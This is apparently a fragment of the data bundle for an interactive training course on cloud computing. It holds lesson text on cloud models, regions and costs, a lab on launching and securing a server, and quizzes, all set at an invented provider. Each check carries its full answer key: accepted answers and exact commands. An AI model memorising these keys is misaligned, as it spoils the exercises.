somebody else runs completely. What is it called?",optionsHtml:["PaaS","IaaS","SaaS","On premises"],explHtml:"Software as a Service. You look after your data, the accounts, and the settings. All the rest is the job of the provider."},{id:"q5",prompt:"You stop a cloud server for the weekend. What do you still pay for?",options:["Its disk","Nothing","The full price","The processor only"],correct:0,explanation:"The hours of the server stop, but its disk still exists, and is stored for you. Reserved addresses cost money, too.",promptHtml:"You stop a cloud server for the weekend. What do you still pay for?",optionsHtml:["Its disk","Nothing","The full price","The processor only"],explHtml:"The hours of the server stop, but its disk still exists, and is stored for you. Reserved addresses cost money, too."}],groups:[{title:"A tour of the console",checks:["region","size","zone"]},{title:"The command line",checks:["login","account","list","region2","old"]},{title:"Rights and money",checks:["deny","event","who","money"]}],walk:`<ol>
<li>Console, look at the other regions: west-1</li>
<li><code>tide-web</code> is of the type s1.small: 2 GB</li>
<li><code>tide-db</code>, Networking: north-1b</li>
<li><code>skerry configure</code>, then <code>skerry identity get-caller-identity</code></li>
<li>The answer names the account: 482019375566</li>
<li><code>skerry compute describe-instances --query &quot;Instances[].{Name:Name,State:State.Name,Type:InstanceType}&quot; --output table</code></li>
<li><code>skerry compute describe-instances --region west-1</code></li>
<li><code>pier-cam</code> uses Ubuntu 20.04</li>
<li><code>skerry compute stop-instances --instance-ids i-...</code>: AccessDenied</li>
<li>Audit log, StopInstances: AccessDenied</li>
<li>Audit log, RunInstances: martin</li>
<li>Billing, Running costs: 146</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What a cloud is, and what you rent there</li>
<li>Which jobs are yours, and which belong to the provider</li>
<li>How to use a cloud console and a cloud command line</li>
<li>What regions and zones are</li>
<li>How a cloud counts your money</li>
</ul>
<p>Skerry Cloud is an invented provider for these labs. It works like the large ones: the same ideas, nearly the same names, and commands with the same grammar. Nothing here costs real money.</p>
<h2 id="s-what-a-cloud-is">What a cloud is</h2>
<p>A <strong>cloud provider</strong> has large halls full of computers, and rents them out in small pieces, by the hour or by the second. You order through a web page, a command or a program, and get your piece a minute later. Behind it is what you already know from this module: hypervisors, virtual machines, virtual networks and containers.</p>
<p>The American institute NIST names five signs of a real cloud: you help yourself, you reach it over the network, many customers share the machines, it grows and shrinks quickly, and use is measured.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>You get</th>
<th>Examples of the kind</th>
<th>You look after</th>
</tr>
</thead>
<tbody><tr>
<td><strong>IaaS</strong>, Infrastructure as a Service</td>
<td>Servers, disks, networks</td>
<td>A virtual server</td>
<td>The system, programs, data</td>
</tr>
<tr>
<td><strong>PaaS</strong>, Platform as a Service</td>
<td>A place to run your program</td>
<td>A managed database, a place for containers</td>
<td>Your program, data</td>
</tr>
<tr>
<td><strong>SaaS</strong>, Software as a Service</td>
<td>A finished program</td>
<td>Mail in the browser</td>
<td>Accounts, settings, data</td>
</tr>
</tbody></table></div>
<p>The opposite is <strong>on premises</strong>: your own computers in your own building.</p>
<h2 id="s-who-is-responsible">Who is responsible</h2>
<p>This is called the <strong>shared responsibility model</strong>, and it is the most important table of this lab:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Layer</th>
<th>Virtual server</th>
<th>Managed database</th>
<th>Program in the browser</th>
</tr>
</thead>
<tbody><tr>
<td>Building, power, hardware, hypervisor</td>
<td>provider</td>
<td>provider</td>
<td>provider</td>
</tr>
<tr>
<td>Operating system, updates</td>
<td><strong>you</strong></td>
<td>provider</td>
<td>provider</td>
</tr>
<tr>
<td>Program</td>
<td><strong>you</strong></td>
<td>provider</td>
<td>provider</td>
</tr>
<tr>
<td>Network rules, settings</td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
</tr>
<tr>
<td>Users, passwords, rights</td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
</tr>
<tr>
<td>Data</td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
<td><strong>you</strong></td>
</tr>
</tbody></table></div>
<p>The last three lines are always yours. Most accidents in clouds happen there, and not in the halls of the provider.</p>
<h2 id="s-regions-and-zones">Regions and zones</h2>
<p>A <strong>region</strong> is a place on the map, for example <code>north-1</code> in Stavanger. A region has several <strong>availability zones</strong>, <code>north-1a</code>, <code>north-1b</code>, <code>north-1c</code>. Each zone is one or more buildings with their own power and network.</p>
<ul>
<li>Choose a region near your users, and one where the law allows your data to be. For personal data of people in the EU, that matters.</li>
<li>Put important things into two zones. A fire or a power cut hits only one.</li>
<li>Most lists show <strong>one region at a time</strong>. Something in another region is easy to forget.</li>
</ul>
<h2 id="s-the-console">The console</h2>
<p>The console is the web page of the provider. All of them are built alike: the services and the region at the top, the pages of a service on the left, lists in the middle, details behind each name.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Skerry</th>
<th>What it is</th>
<th>Names you will meet elsewhere</th>
</tr>
</thead>
<tbody><tr>
<td>Compute</td>
<td>Virtual servers</td>
<td>EC2, Virtual Machines, Compute Engine</td>
</tr>
<tr>
<td>Storage</td>
<td>Files in buckets</td>
<td>S3, Blob Storage, Cloud Storage</td>
</tr>
<tr>
<td>Network</td>
<td>Private networks</td>
<td>VPC, Virtual Network</td>
</tr>
<tr>
<td>Identity</td>
<td>Users and rights</td>
<td>IAM, Entra ID and RBAC</td>
</tr>
<tr>
<td>Audit log</td>
<td>Who did what</td>
<td>CloudTrail, Activity Log, Audit Logs</td>
</tr>
</tbody></table></div>
<h2 id="s-the-command-line">The command line</h2>
<p>Clicking is good for looking. For work that you repeat, use the command. All providers have one.</p>
<pre><code>skerry SERVICE OPERATION --option value
skerry compute describe-instances --output table
skerry compute help
</code></pre>
<p>First it needs an <strong>access key</strong>. It has two halves: the <strong>ID</strong>, like a user name, and the <strong>secret</strong>, like a password. <code>skerry configure</code> asks for both, and writes them into <code>~/.skerry/credentials</code>. Treat this file like a password. Never put it into Git, a chat or an image.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Meaning</th>
</tr>
</thead>
<tbody><tr>
<td><code>--region west-1</code></td>
<td>Another region, only for this command</td>
</tr>
<tr>
<td><code>--output json</code>, <code>text</code>, <code>table</code></td>
<td>Form of the answer. <code>json</code> is the default</td>
</tr>
<tr>
<td><code>--query &#39;...&#39;</code></td>
<td>Only a part of the answer</td>
</tr>
<tr>
<td><code>--profile NAME</code></td>
<td>Another key from the file</td>
</tr>
</tbody></table></div>
<p>The answers are JSON: names with values, in braces, and lists in square brackets. <code>--query</code> cuts something out of it, with a small language called <strong>JMESPath</strong>:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Query</th>
<th>Gives</th>
</tr>
</thead>
<tbody><tr>
<td><code>Instances[].Name</code></td>
<td>The name of every server</td>
</tr>
<tr>
<td><code>Instances[].[Name,State.Name]</code></td>
<td>Two values for each. Good with <code>--output text</code></td>
</tr>
<tr>
<td><code>Instances[].{Name:Name,State:State.Name}</code></td>
<td>The same with headings. Good with <code>--output table</code></td>
</tr>
<tr>
<td><code>Instances[?State.Name==&#39;stopped&#39;].Name</code></td>
<td>Only the ones that are stopped</td>
</tr>
<tr>
<td><code>length(Instances)</code></td>
<td>How many</td>
</tr>
</tbody></table></div>
<p>Put the query in quotes. Text inside it has single quotes, so use double quotes around the whole.</p>
<h2 id="s-rights-and-who-did-what">Rights, and who did what</h2>
<p>Every click and every command is a request to the same door. The cloud asks three things: who are you, may you do this, and it writes the request down. Without a rule that allows it, the answer is <code>AccessDenied</code>. That is good. Work with as few rights as you need.</p>
<p>The <strong>audit log</strong> keeps every request: time, user, address, and the error, if there was one.</p>
<h2 id="s-what-it-costs">What it costs</h2>
<p>You pay for what <strong>exists</strong>, not only for what you use.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Thing</th>
<th>Counted by</th>
</tr>
</thead>
<tbody><tr>
<td>Server</td>
<td>Hour, while it runs. The size decides the price</td>
</tr>
<tr>
<td>Disk</td>
<td>Gigabyte and month, also when the server is stopped</td>
</tr>
<tr>
<td>Public address</td>
<td>Hour, also when nobody uses it</td>
</tr>
<tr>
<td>Storage</td>
<td>Gigabyte and month</td>
</tr>
<tr>
<td>Traffic out</td>
<td>Gigabyte. Traffic in is usually free</td>
</tr>
</tbody></table></div>
<p>A month has about 730 hours. A server for €0.20 an hour is about €146 a month, even if it does nothing.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://csrc.nist.gov/pubs/sp/800/145/final" target="_blank" rel="noopener noreferrer">NIST SP 800-145, The NIST Definition of Cloud Computing</a></li>
<li><a href="https://jmespath.org/tutorial.html" target="_blank" rel="noopener noreferrer">JMESPath tutorial</a></li>
<li><a href="https://www.ncsc.gov.uk/collection/cloud/understanding-cloud-services/cloud-security-shared-responsibility-model" target="_blank" rel="noopener noreferrer">Shared responsibility in the cloud, NCSC</a></li>
</ul>
`,module:"07-virtualisation",rabbits:[{id:"nocloud",title:"There is no cloud",story:"A famous sticker says: there is no cloud, just other people's computers. The Free Software Foundation Europe has given away thousands of them. It is on the laptop of many people who earn their living in the cloud, and it is still the shortest good definition.",clue:"Say it to your terminal, with `echo`: there is no ...",when:"tried(/there is no cloud/i)",link:["Promotion material of the FSFE","https://fsfe.org/contribute/spreadtheword"],clueHtml:"Say it to your terminal, with <code>echo</code>: there is no ..."},{id:"strasbourg",title:"The night the cloud burned",story:"In March 2021, a data centre of a large French provider in Strasbourg burned down in one night. Nobody was hurt. Millions of websites went dark, and some customers learned that their backup had been in the same building. The game Rust lost the data of 25 servers.",clue:"Ask `skerry` which zones a region has: `describe-availability-zones`.",when:"tried(/describe-availability-zones/)",link:["3.6 million websites taken offline, Netcraft","https://www.netcraft.com/blog/ovh-fire"],clueHtml:"Ask <code>skerry</code> which zones a region has: <code>describe-availability-zones</code>."},{id:"redicon",title:"Everything is green",story:"On 28 February 2017, somebody at Amazon mistyped a command, and took away more servers than planned. A large part of the web stopped for four hours. The status page stayed green the whole time: its red icons were stored in the very service that was down.",clue:"Ask for the status: type `skerry status`.",when:"tried(/skerry .*status/)",link:["Summary of the Amazon S3 Service Disruption","https://aws.amazon.com/message/41926/"],clueHtml:"Ask for the status: type <code>skerry status</code>."}]},{schema_version:1,id:"13-cloud-servers",title:"A server in the cloud",summary:"Rent a server, open exactly the doors it needs, log in, find out why another one does not answer, and leave nothing behind that costs money.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["cloud","compute","ssh","security-groups","subnets","metadata"],objectives:["Launch a server that sets itself up","Write firewall rules for the right people only","Log in with a key","Tell a closed door from a missing program","Say what is lost when a server is stopped or terminated"],standards:{nist:["SP 800-210"],mitre_attack:["T1133","T1552.005"],cis:["Control 4","Control 12"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["cloud"],apps:["terminal","console","editor","guide"],open:["terminal"],banner:!1,notify:{title:"Open harbour day",body:"From Lily: on Saturday the harbour is open for everybody, and we need a small page for the visitors. Can you put it on a server at Skerry? The script for it is in ~/setup.sh. And our kiosk page is not reachable. Nobody knows why.",icon:"report"},files:[{path:"/home/learner/setup.sh",content:`#!/bin/bash
# runs once, as root, when the server starts for the first time
apt-get update
apt-get install -y nginx
echo '<h1>Open harbour day</h1><p>Saturday, 10:00 to 17:00, pier 4</p>' > /var/www/html/index.html
`}],cloud:{users:[{name:"learner",policies:["ComputeFullAccess","BillingViewer"],mfa:!0,console:!0,last:0,keys:[{age:12,used:1}]},{name:"ops",policies:["AdministratorAccess"],mfa:!0,console:!0,last:2}],nets:[{name:"harbour",cidr:"10.30.0.0/16",subnets:[{name:"front",cidr:"10.30.1.0/24",public:!0,zone:"a"},{name:"back",cidr:"10.30.2.0/24",zone:"b"}]}],keypairs:["ops"],sgs:[{name:"kiosk-sg",net:"harbour",desc:"Kiosk at the gate",in:["22 0.0.0.0/0","8080 0.0.0.0/0"]},{name:"tide-db-sg",net:"harbour",desc:"Database of the tides",in:["5432 kiosk-sg"]}],instances:[{name:"kiosk",type:"s1.micro",sgs:["kiosk-sg"],subnet:"front",key:"ops",web:`<h1>Welcome to Harbourline</h1>
<p>Ferries: gate 2</p>
`,age:90,encrypted:!0},{name:"tide-db",type:"s1.medium",sgs:["tide-db-sg"],subnet:"back",key:"ops",ports:[5432],age:90,encrypted:!0,disk:40}],costs:{days:48,base:{compute:1.2,storage:.1,network:.24}}}},checks:[{id:"key",title:"Make a key pair `pier`, and save the private key as `~/.ssh/pier.pem`, readable only for you",type:"simulated_state",condition:"has(/home/learner/.ssh/pier.pem, /BEGIN OPENSSH PRIVATE KEY/) && (mode(/home/learner/.ssh/pier.pem, 600) || mode(/home/learner/.ssh/pier.pem, 400))",see:{t:"Keys",id:"s-keys"},near:[{k:"if",cond:"exists(/home/learner/.ssh/pier.pem) && !has(/home/learner/.ssh/pier.pem, /^-----BEGIN/)",html:"The file is there, but it holds more than the key, or nothing. Delete the pair with <code>delete-key-pair</code>, and make it again with <code>--query KeyMaterial --output text</code>."},{k:"if",cond:"has(/home/learner/.ssh/pier.pem, /BEGIN/) && !mode(/home/learner/.ssh/pier.pem, 600)",html:"The key is saved, but others can read it. <code>chmod 600 ~/.ssh/pier.pem</code>"},{k:"cmd",re:"create-key-pair --key-name pier$",fl:"",html:"Now the key is on the screen, and not in a file. Delete the pair, and make it again with <code>&gt;</code> at the end."}],hints:["In the console: Compute, Key pairs, Create key pair. It saves the file for you.","In the terminal: <code>skerry compute create-key-pair --key-name pier</code>, with <code>&gt;</code> into the file, and then <code>chmod</code>.","<code>skerry compute create-key-pair --key-name pier --query KeyMaterial --output text &gt; ~/.ssh/pier.pem</code>, <code>chmod 600 ~/.ssh/pier.pem</code>"],learnHtml:"Without a key, nobody can log in, not even you. The cloud shows the private half only once, so send it straight into a file. <code>--query KeyMaterial --output text</code> cuts out the key itself.",answer:{cmds:["mkdir -p ~/.ssh","skerry compute create-key-pair --key-name pier --query KeyMaterial --output text > ~/.ssh/pier.pem","chmod 600 ~/.ssh/pier.pem"]},titleHtml:"Make a key pair <code>pier</code>, and save the private key as <code>~/.ssh/pier.pem</code>, readable only for you"},{id:"ip",title:"The server should accept SSH only from your office. Which public address has the office? Ask `https://checkip.skerry.example`",type:"answer_submitted",prompt:"Address",accept:["203.0.113.20","203.0.113.20/32"],see:{t:"Security groups",id:"s-security-groups"},near:[{k:"ans",v:"10.20.4.17",html:"That is the address inside the office. The cloud never sees it."}],hints:["<code>curl</code> can ask a server which address it sees.","<code>curl https://checkip.skerry.example</code>","The office has the address <strong>203.0.113.20</strong>."],learnHtml:"Your computer has a private address, such as 10.20.4.17. The internet sees another one, the public address of the office. A firewall rule needs that one.",answer:{v:"203.0.113.20"},titleHtml:"The server should accept SSH only from your office. Which public address has the office? Ask <code>https://checkip.skerry.example</code>"},{id:"sg",title:"Make a security group `open-day`: SSH only from the address of the office, HTTP from everywhere",type:"simulated_state",condition:"ruled(open-day, 22, 203.0.113.20/32) && ruled(open-day, 80, 0.0.0.0/0) && !ruled(open-day, 22, 0.0.0.0/0)",see:{t:"Security groups",id:"s-security-groups"},near:[{k:"if",cond:"ruled(open-day, 22, 0.0.0.0/0)",html:"Port 22 is open to the whole world. Take this rule away, and allow only 203.0.113.20/32."},{k:"if",cond:"ruled(open-day, 22, 203.0.113.20/32) && !ruled(open-day, 80, 0.0.0.0/0)",html:"SSH is right. Now port 80 for everybody, 0.0.0.0/0."},{k:"if",cond:"sg(open-day) && !ruled(open-day, 22, 203.0.113.20/32)",html:"The group is there. Add port 22 from 203.0.113.20/32."}],hints:["In the console: Compute, Security groups, Create security group in the network <code>default</code>. Then Add rule, twice.","In the terminal: <code>create-security-group</code>, then <code>authorize-security-group-ingress</code> for each port. One address is written with <code>/32</code>.","The three commands are in the answer below."],learnHtml:"A new group lets nothing in. You open exactly two doors. SSH is for you, so only your address gets in. The page is for visitors, so everybody may see it.",answer:{cmds:['skerry network create-security-group --group-name open-day --description "Open harbour day"',"skerry network authorize-security-group-ingress --group-name open-day --protocol tcp --port 22 --cidr 203.0.113.20/32","skerry network authorize-security-group-ingress --group-name open-day --protocol tcp --port 80 --cidr 0.0.0.0/0"]},titleHtml:"Make a security group <code>open-day</code>: SSH only from the address of the office, HTTP from everywhere"},{id:"launch",title:"Launch a server `open-day`: Ubuntu 24.04, type `s1.micro`, with your key, your security group, and `setup.sh` as user data",type:"simulated_state",condition:"serverLike(open-day, web, /Open harbour day/) && serveris(open-day, key, pier) && serversg(open-day, open-day) && serveris(open-day, type, s1.micro) && serveris(open-day, state, running)",see:{t:"What a launch needs",id:"s-what-a-launch-needs"},near:[{k:"if",cond:"server(open-day) && serveris(open-day, state, pending)",html:"It is starting. That takes some seconds."},{k:"if",cond:"server(open-day) && !serverLike(open-day, web, /Open harbour/)",html:"The server has no page, because it did not get the script. Terminate it, and launch it again with <code>--user-data file://setup.sh</code>."},{k:"if",cond:"server(open-day) && !serveris(open-day, key, pier)",html:"This server does not have your key. Terminate it, and launch it again with <code>--key-name pier</code>."},{k:"if",cond:"server(open-day) && !serversg(open-day, open-day)",html:"It has another security group. Change it with <code>modify-instance-attribute --instance-id open-day --groups open-day</code>."},{k:"cmd",re:"--user-data (?!file)",fl:"",html:"Without <code>file://</code>, the name itself would be the script. Write <code>--user-data file://setup.sh</code>."}],hints:["The console has a form for it: Compute, Launch instance. The script goes into Advanced details, User data.","In the terminal, it is one command, <code>run-instances</code>. The script is given with <code>file://setup.sh</code>.","<code>skerry compute run-instances --name open-day --image-id img-ubuntu2404 --instance-type s1.micro --key-name pier --security-groups open-day --user-data file://setup.sh</code>"],learnHtml:"Now put it all together. <code>setup.sh</code> installs the web server and writes the page. So you never have to log in to set it up.",answer:{cmds:["cd ~","skerry compute run-instances --name open-day --image-id img-ubuntu2404 --instance-type s1.micro --key-name pier --security-groups open-day --user-data file://setup.sh"]},titleHtml:"Launch a server <code>open-day</code>: Ubuntu 24.04, type <code>s1.micro</code>, with your key, your security group, and <code>setup.sh</code> as user data"},{id:"visit",title:"Open the page of your server with `curl`",type:"simulated_state",condition:'cl-web == "open-day 80 ok"',see:{t:"Networks, subnets and routes",id:"s-networks-subnets-and-routes"},near:[{k:"cmd",re:"curl https",fl:"",html:"This page has no certificate. Use <code>http://</code>, or only the address."},{k:"if",cond:'cl-web == "open-day 80 timeout"',html:"A timeout. Is the server running, and does its group allow port 80?"}],hints:["The address is in the list of servers, as PublicIpAddress.","<code>skerry compute describe-instances --query &quot;Instances[].[Name,PublicIpAddress]&quot; --output text</code>, and then <code>curl</code> with the address.","Both in one line are in the answer below."],learnHtml:"The server has a public address now. In real life, the script would need a minute or two, before the page is there.",answer:{cmds:['curl $(skerry compute describe-instances --instance-ids open-day --query "Instances[0].PublicIpAddress" --output text)']},titleHtml:"Open the page of your server with <code>curl</code>"},{id:"ssh",title:"Log in with your key, as the user `ubuntu`",type:"simulated_state",condition:'cl-ssh == "open-day ok"',see:{t:"Keys",id:"s-keys"},near:[{k:"cmd",re:"ssh .*learner@|ssh -i \\S+ [\\d.]+$",fl:"",html:"The images of Ubuntu have a user called <code>ubuntu</code>. Write <code>ubuntu@</code> in front of the address."},{k:"cmd",re:"^ssh (?!.*-i)",fl:"",html:"SSH does not know which key to use. Add <code>-i ~/.ssh/pier.pem</code>."}],hints:["<code>ssh -i</code> and the file with the key, then the user and the address.","The user is <code>ubuntu</code>. The first time, SSH asks if you trust this computer. The answer is yes.","<code>ssh -i ~/.ssh/pier.pem ubuntu@</code> and the public address."],learnHtml:"You are at home in the terminal, so nothing is new here. Only the key is another one, and the user has the name of the system.",answer:{cmds:['ssh -i ~/.ssh/pier.pem ubuntu@$(skerry compute describe-instances --instance-ids open-day --query "Instances[0].PublicIpAddress" --output text)']},titleHtml:"Log in with your key, as the user <code>ubuntu</code>"},{id:"meta",title:"You are on the server. Ask the metadata service for `instance-type`. It wants a token first",detail:"When you are done, leave the server with `exit`.",type:"simulated_state",condition:"imds == ok",see:{t:"The metadata service",id:"s-the-metadata-service"},near:[{k:"if",cond:"imds == refused",html:"401 means that the token is missing. Get one with PUT, and send it as a header."},{k:"if",cond:'cl-ssh != "open-day ok"',html:"You have to be on the server for this. Log in with ssh first."}],hints:["Try it without a token first: <code>curl http://169.254.169.254/latest/meta-data/instance-type</code>. The answer is 401, Unauthorized.","Get a token with <code>curl -X PUT</code> and a header, and keep it in a variable. The lesson has both lines.","Copy the two lines of the lesson, or show the answer. After that, <code>exit</code>."],learnHtml:"Every server can ask this address about itself. It answers only from inside. Look at the two steps: first a token, then the question. A web program that is tricked into opening an address can usually do only the second one.",answer:{cmds:['TOKEN=$(curl -s -X PUT -H "X-skerry-metadata-token-ttl-seconds: 600" http://169.254.169.254/latest/api/token)','curl -s -H "X-skerry-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/instance-type',"exit"]},titleHtml:"You are on the server. Ask the metadata service for <code>instance-type</code>. It wants a token first",detailHtml:"When you are done, leave the server with <code>exit</code>."},{id:"why",title:'Now the kiosk. `curl` to its address waits, and then gives up. Another server that has no web program would say "connection refused" at once. What stops you here?',type:"answer_submitted",prompt:"security group, web program or broken disk",accept:["security group","the security group","firewall","kiosk-sg","a security group","the firewall"],see:{t:"Look for the fault",id:"s-look-for-the-fault"},near:[{k:"ans",v:"web program",html:"If only the program were missing, the answer would be &quot;connection refused&quot;, and it would come at once."},{k:"ans",v:"route",html:"A good thought. But the subnet <code>front</code> has a way to the internet. The map in the console shows it."},{k:"ans",v:"broken disk",html:"A server with a broken disk would not be running at all."}],hints:["Try it: <code>curl</code> to the public address of <code>kiosk</code>. It takes a while, and then &quot;Timeout was reached&quot;.","Look at the inbound rules of <code>kiosk-sg</code> in the console. Is port 80 there?","The <strong>security group</strong> allows 22 and 8080, but not 80. So the packets are dropped."],learnHtml:"This difference saves hours. Silence means that something throws your packets away. A quick &quot;refused&quot; means that they arrive, but nobody is at home. The lesson has a table for it.",answer:{v:"security group"},titleHtml:"Now the kiosk. <code>curl</code> to its address waits, and then gives up. Another server that has no web program would say &quot;connection refused&quot; at once. What stops you here?"},{id:"kiosk",title:"Repair the group `kiosk-sg`: HTTP for everybody. And close the port that nobody uses",type:"simulated_state",condition:"ruled(kiosk-sg, 80, 0.0.0.0/0) && unruled(kiosk-sg, 8080, 0.0.0.0/0)",see:{t:"Security groups",id:"s-security-groups"},near:[{k:"if",cond:"ruled(kiosk-sg, 80, 0.0.0.0/0) && ruled(kiosk-sg, 8080, 0.0.0.0/0)",html:"The page works again. Now take the rule for 8080 away."},{k:"if",cond:"unruled(kiosk-sg, 8080, 0.0.0.0/0) && !ruled(kiosk-sg, 80, 0.0.0.0/0)",html:"8080 is closed. Now open port 80 for everybody."}],hints:["Console: Compute, Security groups, <code>kiosk-sg</code>. Add a rule, delete a rule.","<code>authorize-security-group-ingress</code> opens, <code>revoke-security-group-ingress</code> closes. Both need port and source.","The two commands are in the answer below."],learnHtml:"Somebody moved the program from port 8080 to 80, and forgot the firewall. This happens every day. Clean up both sides: open what is needed, and close what is not.",answer:{cmds:["skerry network authorize-security-group-ingress --group-name kiosk-sg --protocol tcp --port 80 --cidr 0.0.0.0/0","skerry network revoke-security-group-ingress --group-name kiosk-sg --protocol tcp --port 8080 --cidr 0.0.0.0/0"]},titleHtml:"Repair the group <code>kiosk-sg</code>: HTTP for everybody. And close the port that nobody uses"},{id:"world",title:"The same group lets the whole internet knock at SSH. Allow it only from the office",type:"simulated_state",condition:"unruled(kiosk-sg, 22, 0.0.0.0/0) && worldclosed(kiosk, 22) && officeopen(kiosk, 22)",see:{t:"Security groups",id:"s-security-groups"},near:[{k:"if",cond:"ruled(kiosk-sg, 22, 203.0.113.20/32) && ruled(kiosk-sg, 22, 0.0.0.0/0)",html:"Your new rule changes nothing, while the old one is still there. One matching rule is enough. Revoke <code>0.0.0.0/0</code>."},{k:"if",cond:"unruled(kiosk-sg, 22, 0.0.0.0/0) && !officeopen(kiosk, 22)",html:"Now nobody can log in, not even you. Allow port 22 from 203.0.113.20/32."}],hints:["SSH from the office is <code>203.0.113.20/32</code>.","Authorize port 22 for the office, then revoke it for <code>0.0.0.0/0</code>.","The two commands are in the answer below."],learnHtml:"This is the most common mistake in clouds. The rule was made for a test, and it stayed. Add the right rule first, then take the wrong one away. In this order, you never lock yourself out.",answer:{cmds:["skerry network authorize-security-group-ingress --group-name kiosk-sg --protocol tcp --port 22 --cidr 203.0.113.20/32","skerry network revoke-security-group-ingress --group-name kiosk-sg --protocol tcp --port 22 --cidr 0.0.0.0/0"]},titleHtml:"The same group lets the whole internet knock at SSH. Allow it only from the office"},{id:"private",title:"`tide-db` has no public address, and that is right. In which subnet is it?",type:"answer_submitted",prompt:"Name",accept:["back"],see:{t:"Networks, subnets and routes",id:"s-networks-subnets-and-routes"},near:[{k:"ans",v:"front",html:"That is the public one, with the kiosk in it."},{k:"ans",v:"harbour",html:"That is the name of the whole network."}],hints:["Console: Network, Map, shows both subnets and what is in them.","Or look at the tab Networking of the server.","It is in the subnet <strong>back</strong>, 10.30.2.0/24."],learnHtml:"The database holds the data, so it stands in the back. Its subnet has no route to the internet. Only servers of the same network can talk to it, and only if the security group agrees.",answer:{v:"back"},titleHtml:"<code>tide-db</code> has no public address, and that is right. In which subnet is it?"},{id:"protect",title:"Nobody should delete `tide-db` by mistake. Turn on its termination protection",type:"simulated_state",condition:"serveris(tide-db, protect, true)",see:{t:"Stop, terminate, and addresses",id:"s-stop-terminate-and-addresses"},near:[{k:"cmd",re:"stop-instances",fl:"",html:"Stop is something else: it switches the server off. The protection is an attribute of the server."}],hints:["Console: open <code>tide-db</code>, and look at the last line of its details.","In the terminal, it is <code>modify-instance-attribute</code> with <code>--disable-api-termination</code>.","<code>skerry compute modify-instance-attribute --instance-id tide-db --disable-api-termination</code>"],learnHtml:"One wrong click, and a terminated server is gone, together with its disk. The protection does not stop a bad person with enough rights. But it stops a tired one.",answer:{cmds:["skerry compute modify-instance-attribute --instance-id tide-db --disable-api-termination"]},titleHtml:"Nobody should delete <code>tide-db</code> by mistake. Turn on its termination protection"},{id:"fixed",title:"The poster needs an address that stays, even when the server was stopped. Reserve one, and give it to `open-day`",type:"simulated_state",condition:"addressof(open-day)",see:{t:"Stop, terminate, and addresses",id:"s-stop-terminate-and-addresses"},near:[{k:"if",cond:"!noaddress(idle) && !addressof(open-day)",html:"You have reserved an address, but it is not used yet. Associate it with <code>open-day</code>."}],hints:["Console: Compute, Addresses, Allocate address, then Associate.","<code>allocate-address</code> tells you an AllocationId. <code>associate-address</code> needs it, and the name of the server.","The answer below keeps the id in a variable."],learnHtml:"A normal public address belongs to the server only while it runs. After a stop and a start, it has another one, and the poster is wrong. A reserved address is yours, until you give it back.",answer:{cmds:["ADDR=$(skerry compute allocate-address --query AllocationId --output text)","skerry compute associate-address --instance-id open-day --allocation-id $ADDR"]},titleHtml:"The poster needs an address that stays, even when the server was stopped. Reserve one, and give it to <code>open-day</code>"},{id:"end",title:"It is Sunday. Terminate `open-day`, and give the address back, so that nothing costs money any more",type:"simulated_state",condition:"noserver(open-day) && noaddress(idle)",after:"fixed",see:{t:"Stop, terminate, and addresses",id:"s-stop-terminate-and-addresses"},near:[{k:"if",cond:"noserver(open-day) && !noaddress(idle)",html:"The server is gone. The address still costs money. Release it."},{k:"cmd",re:"stop-instances",fl:"",html:"A stopped server still has a disk that costs money. For the end, it is <code>terminate-instances</code>."}],hints:["<code>terminate-instances</code> first. While the server uses the address, it cannot be released.","Then <code>release-address</code> with the AllocationId. <code>describe-addresses</code> shows it, if you have forgotten it.","The two commands are in the answer below. The console can do both, too."],learnHtml:"The most expensive servers are the forgotten ones. Clean up on the day when you are done. Terminate deletes the server and its disk. The reserved address is separate, and has to be released.",answer:{cmds:["skerry compute terminate-instances --instance-ids open-day",'sleep 2; skerry compute release-address --allocation-id $(skerry compute describe-addresses --query "Addresses[0].AllocationId" --output text)']},titleHtml:"It is Sunday. Terminate <code>open-day</code>, and give the address back, so that nothing costs money any more"}],flags:[],quiz:[{id:"q1",prompt:"A connection to a cloud server hangs, and ends with a timeout. What is the most likely reason?",options:["The program on the server has crashed","The server has run out of memory","The password or the key is wrong","A rule of the firewall is missing"],correct:3,explanation:"A security group drops packets silently. If the packets arrive and no program listens, the server answers at once: connection refused.",promptHtml:"A connection to a cloud server hangs, and ends with a timeout. What is the most likely reason?",optionsHtml:["The program on the server has crashed","The server has run out of memory","The password or the key is wrong","A rule of the firewall is missing"],explHtml:"A security group drops packets silently. If the packets arrive and no program listens, the server answers at once: connection refused."},{id:"q2",prompt:"What happens to the disk of a server that you terminate?",options:["It is usually deleted, too","It is sent to you","It moves to another server","It stays for 30 days"],correct:0,explanation:"Terminate means delete. The system disk goes with the server, unless you have changed that setting. Stop keeps the disk.",promptHtml:"What happens to the disk of a server that you terminate?",optionsHtml:["It is usually deleted, too","It is sent to you","It moves to another server","It stays for 30 days"],explHtml:"Terminate means delete. The system disk goes with the server, unless you have changed that setting. Stop keeps the disk."},{id:"q3",prompt:"Which source belongs into a rule for a database port?",options:["The security group of the web servers","The public address of the provider","0.0.0.0/0, with a long password","All addresses of your own country"],correct:0,explanation:"A group as the source means: only servers in that group. It still works when addresses change.",promptHtml:"Which source belongs into a rule for a database port?",optionsHtml:["The security group of the web servers","The public address of the provider","0.0.0.0/0, with a long password","All addresses of your own country"],explHtml:"A group as the source means: only servers in that group. It still works when addresses change."},{id:"q4",prompt:"Why is the address 169.254.169.254 interesting for attackers?",options:["It is the address of the administrator's computer","It answers with the passwords of all users","It can give out the keys of the server's role","It is the way into the network of the provider"],correct:2,explanation:"If a web program can be tricked into opening addresses, it can fetch these keys. A required token makes this much harder.",promptHtml:"Why is the address 169.254.169.254 interesting for attackers?",optionsHtml:["It is the address of the administrator&#39;s 